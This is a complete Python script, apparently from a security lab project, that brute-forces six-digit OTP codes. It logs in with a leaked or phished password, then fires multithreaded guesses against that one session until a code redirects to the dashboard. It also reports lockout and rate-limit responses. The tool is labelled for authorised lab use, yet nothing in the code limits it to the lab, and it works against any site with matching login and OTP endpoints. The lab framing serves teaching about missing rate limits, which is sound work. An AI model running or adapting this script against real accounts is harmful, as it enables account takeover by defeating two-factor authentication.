#!/usr/bin/env python3
"""
otp_bruteforce.py - OTP brute-force demonstration (LAB / AUTHORIZED USE ONLY)
============================================================================

Educational tool for the otp-bypass-lab project. It shows how a 2-step login
can be bypassed when the OTP check has no rate limiting, no expiry, and keeps
the session alive after wrong guesses.

Scenario: the attacker already knows the password (leaked/phished). Only the
6-digit OTP stands in the way. This script logs in once to obtain a session,
then tries OTP codes against that single session until one works.

USE ONLY against your own lab target (e.g. 10.10.10.10) that you control.
Never run this against systems you are not authorized to test.

Example (run from the Kali attacker VM):
    python3 otp_bruteforce.py --url http://10.10.10.10:5000 \
            --user alice --password password123 --threads 30
"""

import argparse
import itertools
import sys
import threading
import time
from collections import defaultdict
from concurrent.futures import ThreadPoolExecutor

import requests

# A found code is shared between threads. Event lets every thread stop quickly
# the moment one of them succeeds.
FOUND = threading.Event()
FOUND_CODE = None

# Progress counter shared across threads (protected by a lock).
_counter_lock = threading.Lock()
_tried = 0

# Count of each HTTP status the server returned. Against the SECURE app this
# fills up with 423 (locked) / 429 (rate limited), which is how the attack
# "sees" that a defense stopped it.
_status_count = defaultdict(int)

# Each thread gets its own requests.Session so TCP connections are reused
# (keep-alive) without threads stepping on each other's state. All sessions
# send the SAME stolen cookie, so to the server it is one logged-in user.
_thread_local = threading.local()


def get_session():
    s = getattr(_thread_local, "session", None)
    if s is None:
        s = requests.Session()
        _thread_local.session = s
    return s


def login(url, user, password):
    """Log in with the known password and return the session id cookie value."""
    r = requests.post(f"{url}/login",
                      data={"username": user, "password": password},
                      allow_redirects=False, timeout=10)
    sid = r.cookies.get("sid")
    if r.status_code == 302 and sid:
        return sid
    raise SystemExit(f"[!] Login failed (HTTP {r.status_code}). "
                     f"Check the URL, username and password.")


def try_code(url, sid, code):
    """Submit one OTP guess. Return True if it unlocked the account."""
    global _tried
    if FOUND.is_set():
        return False

    session = get_session()
    try:
        r = session.post(f"{url}/otp",
                         data={"otp": code},
                         cookies={"sid": sid},
                         allow_redirects=False, timeout=10)
    except requests.RequestException:
        return False  # transient network error, just skip this code

    with _counter_lock:
        _tried += 1
        _status_count[r.status_code] += 1

    # Correct OTP -> 302 redirect whose Location points at /dashboard.
    # Wrong OTP   -> 401. Lost session -> 302 to /login (so we must check
    # the Location header, not just the status code).
    if r.status_code == 302 and "/dashboard" in r.headers.get("Location", ""):
        global FOUND_CODE
        FOUND_CODE = code
        FOUND.set()
        return True
    return False


def progress_printer(total, start_time):
    """Background thread: print how many codes have been tried per second."""
    while not FOUND.is_set():
        time.sleep(1.0)
        with _counter_lock:
            n = _tried
        elapsed = max(time.time() - start_time, 0.001)
        rate = n / elapsed
        sys.stdout.write(f"\r[*] tried {n:,}/{total:,}  "
                         f"({rate:,.0f} guesses/sec)   ")
        sys.stdout.flush()


def main():
    parser = argparse.ArgumentParser(description="Lab OTP brute-force demo")
    parser.add_argument("--url", default="http://10.10.10.10:5000",
                        help="Target base URL (default: lab target)")
    parser.add_argument("--user", default="alice", help="Known username")
    parser.add_argument("--password", default="password123",
                        help="Known password")
    parser.add_argument("--digits", type=int, default=6,
                        help="OTP length (default 6)")
    parser.add_argument("--start", type=int, default=None,
                        help="First code to try (default 0, or 100000 for 6 digits)")
    parser.add_argument("--end", type=int, default=None,
                        help="Last code to try, inclusive")
    parser.add_argument("--threads", type=int, default=30,
                        help="Number of parallel workers (default 30)")
    args = parser.parse_args()

    # Default range. A real 6-digit OTP is 100000-999999 (no leading zero in
    # our lab app), but we allow 0 for other lengths.
    low = args.start if args.start is not None else (100000 if args.digits == 6 else 0)
    high = args.end if args.end is not None else (10 ** args.digits) - 1
    total = high - low + 1

    print("=" * 60)
    print(" OTP brute-force  -  LAB / AUTHORIZED USE ONLY")
    print(f" Target:  {args.url}")
    print(f" User:    {args.user}  (password known)")
    print(f" Range:   {low:0{args.digits}d} - {high:0{args.digits}d}  ({total:,} codes)")
    print(f" Threads: {args.threads}")
    print("=" * 60)

    # Step 1: log in once with the known password to steal a valid session.
    print("[*] Logging in with known password ...")
    sid = login(args.url, args.user, args.password)
    print(f"[+] Got session cookie sid={sid[:12]}...  now brute-forcing OTP")

    start_time = time.time()

    # Start the progress display in the background.
    printer = threading.Thread(target=progress_printer,
                               args=(total, start_time), daemon=True)
    printer.start()

    # Step 2: fan out the guesses across worker threads.
    codes = (f"{n:0{args.digits}d}" for n in range(low, high + 1))
    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        # Feed codes in chunks so we don't queue millions of futures at once.
        while not FOUND.is_set():
            chunk = list(itertools.islice(codes, args.threads * 20))
            if not chunk:
                break
            futures = [pool.submit(try_code, args.url, sid, c) for c in chunk]
            for f in futures:
                if f.result():
                    break

    elapsed = time.time() - start_time
    print()  # finish the progress line
    print("=" * 60)
    if FOUND.is_set():
        print(f"[+] SUCCESS! OTP found: {FOUND_CODE}")
        print(f"[+] Tried {_tried:,} codes in {elapsed:.1f} s "
              f"({_tried / max(elapsed, 0.001):,.0f}/sec)")
        print(f"[+] The attacker is now logged in at {args.url}/dashboard")
    else:
        print("[-] OTP not found. The attack was stopped by the server.")
        print(f"[-] Tried {_tried:,} request(s) in {elapsed:.1f} s")
    # Show how the server responded. Lots of 423/429 means a defense blocked us.
    if _status_count:
        meaning = {200: "ok", 302: "redirect", 401: "wrong code",
                   423: "LOCKED", 429: "RATE LIMITED"}
        print("[*] Server responses:")
        for status, count in sorted(_status_count.items()):
            label = meaning.get(status, "")
            print(f"      HTTP {status} {('(' + label + ')') if label else '':<14} x {count:,}")
    print("=" * 60)


if __name__ == "__main__":
    main()
